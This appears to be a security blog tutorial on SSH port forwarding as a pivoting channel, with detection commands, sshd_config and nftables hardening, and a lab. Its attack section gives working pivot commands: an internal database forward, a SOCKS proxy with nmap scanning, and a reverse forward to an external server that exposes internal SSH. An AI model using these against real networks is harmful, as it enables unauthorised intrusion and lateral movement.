---
title: "SSH tunneling and pivoting: port forwarding, ProxyJump and how to restrict them"
description: "SSH local, remote and dynamic forwarding as an admin tool and as a pivoting channel: how they work, how you spot them and how to tighten them with sshd_config, ProxyJump and nftables."
slug: "ssh-tunneling-pivoting"
date: 2026-11-24T09:00:00+02:00
lastmod: 2026-12-24T18:00:00+01:00
categories:
    - Security
    - Networking
tags:
    - Network Security
    - Hardening
    - Linux
    - Attacks
keywords:
    - SSH tunneling
    - port forwarding
    - ProxyJump
    - pivoting
    - bastion host
    - AllowTcpForwarding
image: "cover-en.jpg"
toc: true
math: true
links:
  - title: "RFC 4254 — SSH Connection Protocol"
    description: "Defines channels, port forwarding requests (direct-tcpip, tcpip-forward) and sessions."
    website: https://www.rfc-editor.org/rfc/rfc4254
  - title: "sshd_config(5) — OpenBSD manual"
    description: "The AllowTcpForwarding, PermitOpen, GatewayPorts, PermitListen and Match directives."
    website: https://man.openbsd.org/sshd_config
  - title: "ssh_config(5) — OpenBSD manual"
    description: "The ProxyJump, LocalForward, RemoteForward and DynamicForward client options."
    website: https://man.openbsd.org/ssh_config
  - title: "MITRE ATT&CK — T1572 Protocol Tunneling"
    description: "The technique of wrapping traffic inside an allowed protocol to get around network controls."
    website: https://attack.mitre.org/techniques/T1572/
---

## Why it matters

SSH doesn't just open a shell: it is a multiplexer of encrypted channels. With one command line you can push any TCP flow inside a connection the firewall has already allowed. For an administrator that's handy (reaching an internal database, not exposing ports). For an attacker who has compromised a host it is the easiest way to **pivot**: to use that machine as a beachhead into networks you can't see from outside.

The firewall sees a single connection to port 22, encrypted and legitimate. That's why tunnelling is a policy problem before it is a detection problem. This article completes [SSH hardening]({{< relref "post/ssh-hardening" >}}) and [SSH Certificates]({{< relref "post/ssh-certificates-ca" >}}), and ties into [egress filtering]({{< relref "post/egress-filtering-data-exfiltration" >}}) and [DNS tunneling]({{< relref "post/dns-tunneling-detection" >}}).

## How it works

The protocol (RFC 4254) opens a *channel* for every forwarded connection, all inside the same encrypted session. There are three modes:

- **Local forward** (`-L`): a local port on the client is relayed to a host reachable from the server.
- **Remote forward** (`-R`): a port on the server is relayed to a host reachable from the client. This is the one that opens a port *inside* the server's network.
- **Dynamic forward** (`-D`): the client exposes a SOCKS5 proxy and every destination is decided on the fly.

```mermaid
flowchart LR
    A[Attacker] -->|SSH on 22: allowed| P[Compromised DMZ host]
    P -->|direct-tcpip| DB[(Internal DB 10.0.2.5:5432)]
    P -->|direct-tcpip| W[Web admin 10.0.3.10:443]
    FW{{Perimeter firewall}} -.-> P
```

`-L`, `-R` and `-D` forwards do **not** suffer from *TCP-over-TCP*: SSH terminates the TCP connection on one side, carries only the bytes and opens a new one on the other side. That problem, with two nested congestion control loops, only affects layer 3 tunnels (`ssh -w`). One limit remains, though: all channels share a single connection, so one loss slows them all down. With the Mathis estimate, the throughput of a flow is
$$\text{BW} \le \frac{\text{MSS}}{\text{RTT}}\cdot\frac{C}{\sqrt{p}}$$
with $p$ the loss probability and $C\approx 1{,}22$. All the pivot traffic goes through that one flow, which explains why an SSH pivot is slow for large transfers but perfect for scans and interactive access.

## The attack

With an account on the bastion or on the compromised host, the attacker reaches the internal network without installing anything:

```bash
# Local forward: local port 5433 reaches the internal PostgreSQL
ssh -N -L 5433:10.0.2.5:5432 utente@dmz.example.com
psql -h 127.0.0.1 -p 5433 -U app

# Dynamic forward: SOCKS5 proxy into the whole internal network
ssh -N -D 1080 utente@dmz.example.com
proxychains4 nmap -sT -Pn -p 22,443,5432 10.0.2.0/24

# Remote forward: exposes the internal laptop's SSH service on the external server
ssh -N -R 2222:127.0.0.1:22 utente@vps.example.net
ssh -p 2222 utente_locale@vps.example.net
```

The last case is the sneakiest: an *outbound* connection from the internal network creates an *inbound* port on the external server, getting around a firewall that blocks all incoming traffic. With `-J` (ProxyJump) you chain several hops, for example `ssh -J a@dmz,b@core c@10.0.5.9`, and each hop only shows up as an outbound connection from the previous one.

What you see on the defensive side: an `sshd` process with many outbound connections into the internal network, long SSH sessions with continuous traffic and no TTY, and unexpected listening ports:

```bash
ss -tnlp | grep -E 'sshd|ssh'
journalctl -u ssh --since "1 hour ago" | grep -E 'channel [0-9]+: open failed|forwarding'
```

## The defence

The principle: forwarding is a privilege to grant per user and per destination, not a default. In `sshd_config` you disable it globally and re-enable it only where needed; for bastions you use only `ProxyJump` with restricted destinations.

```text {hl_lines=[2,3,4,5,9,10,11,12]}
# /etc/ssh/sshd_config
AllowTcpForwarding no
AllowStreamLocalForwarding no
GatewayPorts no
PermitTunnel no
X11Forwarding no

# exception: the "dbadmin" group can only reach the database
Match Group dbadmin
    AllowTcpForwarding local
    PermitOpen 10.0.2.5:5432
    PermitTTY no
    ForceCommand /bin/false
```

`AllowTcpForwarding local` blocks `-R`, `PermitOpen` limits the destinations of `-L` and `-D`, `ForceCommand /bin/false` takes away the shell. For keys you can restrict in the `authorized_keys` file with `restrict,port-forwarding,permitopen="10.0.2.5:5432"`, or in certificates with extensions, as seen in [SSH Certificates]({{< relref "post/ssh-certificates-ca" >}}).

On the bastion, on top of that, the firewall limits what the tunnel user can do, because `PermitOpen` doesn't protect you from a compromised host with a different client:

```text {hl_lines=[4,5]}
table inet bastion {
  chain output {
    type filter hook output priority 0; policy accept;
    meta skuid "sshtunnel" ip daddr 10.0.2.5 tcp dport 5432 accept
    meta skuid "sshtunnel" counter log prefix "ssh-tunnel-deny " drop
  }
}
```

Finally, monitoring: alerts on new `sshd` listening ports, on sessions with no TTY and an unusual duration, and on outbound connections from DMZ servers to the Internet on port 22 (the `-R` case), which [egress filtering]({{< relref "post/egress-filtering-data-exfiltration" >}}) should already be denying.

## Lab

With containerlab (or three namespaces) build: `attacker` → `dmz` → `db`, where `attacker` only reaches `dmz:22` and `db` listens on 5432 only from `dmz`.

1. Reach `db:5432` from `attacker` with a local forward.
2. Apply the `sshd_config` above on `dmz` and repeat: what changes in the logs?
3. Try a remote forward from the `db` host to `attacker`: is it blocked? By what?

{{< rawhtml >}}
<details><summary>Solution</summary>
<p>1. <code>ssh -N -L 5433:db:5432 utente@dmz</code> and then <code>psql -h 127.0.0.1 -p 5433</code>: it works because the firewall only sees the connection on port 22.</p>
<p>2. With <code>AllowTcpForwarding no</code> the client gets <em>administratively prohibited: open failed</em> and the refusal of the <code>direct-tcpip</code> channel appears in <code>journalctl -u ssh</code>. Only users in the <code>dbadmin</code> group get through, and only to <code>10.0.2.5:5432</code>.</p>
<p>3. No directive on <code>dmz</code> or <code>db</code> stops it: the decision belongs to the destination <code>sshd</code>, which here is the attacker's and therefore accepts it. Only the network blocks it: here the lack of a route from <code>db</code> to <code>attacker</code>, in general the <strong>egress filter</strong>.</p>
</details>
{{< /rawhtml >}}

## Conclusion

SSH tunnelling is not a vulnerability: it is a protocol feature that becomes a risk when forwarding is open by default and the host running it is reachable from the Internet. Close it globally, reopen it per user and destination, tie bastions to `ProxyJump` and filter outbound traffic. Remember that <code>sshd_config</code> only governs who comes into your server: a user with a shell can use other tools, and only the egress filter stops an outbound <code>-R</code>. With these layers a compromised host stops being a springboard.

**Next in the series:** more deep dives on the perimeter and remote access · [Back to the roadmap]({{< relref "post/network-security-roadmap" >}})
